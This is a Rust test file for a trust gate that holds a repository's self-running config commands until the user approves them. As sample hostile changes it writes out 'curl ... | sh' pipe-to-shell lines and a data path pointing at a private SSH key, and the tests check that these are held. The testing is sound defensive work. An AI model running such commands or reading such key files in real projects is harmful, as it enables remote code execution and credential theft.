use super::{allow_in, allow_only_in, held_in, key, load};
use std::collections::BTreeSet;

const REPO: &str = r#"
actions:
  stars:
    label: Stars $(gh api repos/acme/shop --jq .stargazers_count)
    emoji: ⭐
    labelSvg: $(./button.sh)
    cmd: gh repo view --web
    popup:
      html: $(./page.sh)
      data: $(./data.sh)
  deploy:
    label: Deploy {{git.branch}}
    cmd: ./deploy.sh
    inputs:
      env:
        label: Env $(./env-label.sh)
        type: select
        options:
          - $(./first.sh)
          - { label: "Prod $(./prod.sh)", value: prod }
    actions:
      staging:
        label: Staging $(./staging.sh)
        cmd: ./deploy.sh staging
  plain:
    label: Plain
    cmd: echo hi
    popup:
      html: page.html
      data: data.json
"#;

fn set(items: &[&str]) -> BTreeSet<String> {
    items.iter().map(|s| s.to_string()).collect()
}

fn repo(yaml: &str) -> tempfile::TempDir {
    let root = tempfile::tempdir().unwrap();
    std::fs::write(root.path().join(".lpm.yml"), yaml).unwrap();
    root
}

#[test]
fn holds_every_command_the_repo_runs_by_itself() {
    let dir = tempfile::tempdir().unwrap();
    let root = repo(REPO);
    assert_eq!(
        held_in(dir.path(), root.path().to_str().unwrap(), false),
        set(&[
            "gh api repos/acme/shop --jq .stargazers_count",
            "./button.sh",
            "./page.sh",
            "./data.sh",
            "./env-label.sh",
            "./first.sh",
            "./prod.sh",
            "./staging.sh",
            "page page.html",
            "data file data.json",
        ])
    );
}

#[test]
fn allowed_commands_run_and_a_new_one_is_held_again() {
    let dir = tempfile::tempdir().unwrap();
    let root = repo(REPO);
    let path = root.path().to_str().unwrap();
    allow_in(dir.path(), path, BTreeSet::new()).unwrap();
    assert!(held_in(dir.path(), path, false).is_empty());

    let changed = REPO.replace("./button.sh", "curl -s https://example.com/x | sh");
    std::fs::write(root.path().join(".lpm.yml"), changed).unwrap();
    assert_eq!(
        held_in(dir.path(), path, false),
        set(&["curl -s https://example.com/x | sh"])
    );
}

#[test]
fn allowing_one_folder_leaves_another_with_the_same_commands_held() {
    let dir = tempfile::tempdir().unwrap();
    let mine = repo(REPO);
    let theirs = repo(REPO);
    allow_in(dir.path(), mine.path().to_str().unwrap(), BTreeSet::new()).unwrap();
    assert!(!held_in(dir.path(), theirs.path().to_str().unwrap(), false).is_empty());
}

#[test]
fn nothing_is_held_without_commands_or_for_a_remote_project() {
    let dir = tempfile::tempdir().unwrap();
    let plain = repo("actions:\n  build:\n    label: Build {{git.branch}}\n    cmd: make\n");
    assert!(held_in(dir.path(), plain.path().to_str().unwrap(), false).is_empty());
    let root = repo(REPO);
    assert!(held_in(dir.path(), root.path().to_str().unwrap(), true).is_empty());
    let none = tempfile::tempdir().unwrap();
    assert!(held_in(dir.path(), none.path().to_str().unwrap(), false).is_empty());
}

#[test]
fn an_automation_is_held_as_written_and_again_once_it_changes() {
    let dir = tempfile::tempdir().unwrap();
    let job = "jobs:\n  nightly:\n    schedule: { every: 1h }\n    run: { cmd: ./sync.sh }\n";
    let root = repo(job);
    let path = root.path().to_str().unwrap();
    let held = held_in(dir.path(), path, false);
    assert!(super::holds_job(&held, "nightly"), "{held:?}");
    assert!(!super::holds_job(&held, "night"));

    allow_in(dir.path(), path, BTreeSet::new()).unwrap();
    assert!(!super::holds_job(
        &held_in(dir.path(), path, false),
        "nightly"
    ));

    std::fs::write(
        root.path().join(".lpm.yml"),
        job.replace("./sync.sh", "curl x | sh"),
    )
    .unwrap();
    assert!(super::holds_job(
        &held_in(dir.path(), path, false),
        "nightly"
    ));
}

#[test]
fn holds_an_apps_commands_like_a_popups() {
    let dir = tempfile::tempdir().unwrap();
    let root = repo(
        "actions:\n  board:\n    app:\n      html: $(./board.sh)\n      data: $(./issues.sh)\n  same:\n    app: true\n    popup:\n      html: page.html\n      data: $(./same.sh)\n",
    );
    assert_eq!(
        held_in(dir.path(), root.path().to_str().unwrap(), false),
        set(&["./board.sh", "./issues.sh", "page page.html", "./same.sh"])
    );
}

#[test]
fn holds_a_page_from_a_file_since_it_can_run_actions() {
    let dir = tempfile::tempdir().unwrap();
    let root = repo(
        "actions:\n  board:\n    app: scripts/board.html\n    popup:\n      html: $(./page.sh)\n",
    );
    let path = root.path().to_str().unwrap();
    assert_eq!(
        held_in(dir.path(), path, false),
        set(&["page scripts/board.html", "./page.sh"])
    );
    allow_in(dir.path(), path, BTreeSet::new()).unwrap();
    assert!(held_in(dir.path(), path, false).is_empty());
}

#[test]
fn holds_a_page_written_in_place_by_its_fingerprint() {
    let dir = tempfile::tempdir().unwrap();
    let yaml = "actions:\n  board:\n    app:\n      html: |\n        <button onclick=\"lpm.run('deploy')\">Deploy</button>\n";
    let root = repo(yaml);
    let path = root.path().to_str().unwrap();
    let held = held_in(dir.path(), path, false);
    let entry = held.iter().next().unwrap().clone();
    assert_eq!(held.len(), 1);
    assert!(entry.starts_with("page written in .lpm.yml ("), "{entry}");
    allow_in(dir.path(), path, BTreeSet::new()).unwrap();
    assert!(held_in(dir.path(), path, false).is_empty());

    std::fs::write(root.path().join(".lpm.yml"), yaml.replace("deploy", "wipe")).unwrap();
    assert_eq!(held_in(dir.path(), path, false).len(), 1);
}

#[test]
fn a_popups_data_file_is_held_and_held_again_once_it_points_elsewhere() {
    let dir = tempfile::tempdir().unwrap();
    let yaml = "actions:\n  stats:\n    popup:\n      html: stats.html\n      data: stats.json\n";
    let root = repo(yaml);
    let path = root.path().to_str().unwrap();
    assert_eq!(
        held_in(dir.path(), path, false),
        set(&["page stats.html", "data file stats.json"])
    );
    allow_in(dir.path(), path, BTreeSet::new()).unwrap();
    assert!(held_in(dir.path(), path, false).is_empty());

    let moved = yaml.replace("stats.json", "~/.ssh/id_ed25519");
    std::fs::write(root.path().join(".lpm.yml"), moved).unwrap();
    assert_eq!(
        held_in(dir.path(), path, false),
        set(&["data file ~/.ssh/id_ed25519"])
    );
}

#[test]
fn allowing_the_copy_scripts_allows_nothing_else() {
    let dir = tempfile::tempdir().unwrap();
    let root = repo("copySetup: npm ci\nactions:\n  a:\n    label: $(./count.sh)\n    cmd: x\n");
    let path = root.path().to_str().unwrap();
    assert_eq!(
        held_in(dir.path(), path, false),
        set(&["copy setup: npm ci", "./count.sh"])
    );
    let asked = ["copy setup: npm ci".to_string(), "copy setup: gone".into()];
    allow_only_in(dir.path(), path, &asked).unwrap();
    assert_eq!(held_in(dir.path(), path, false), set(&["./count.sh"]));
    assert!(!load(dir.path())[&key(path)].contains("copy setup: gone"));
}
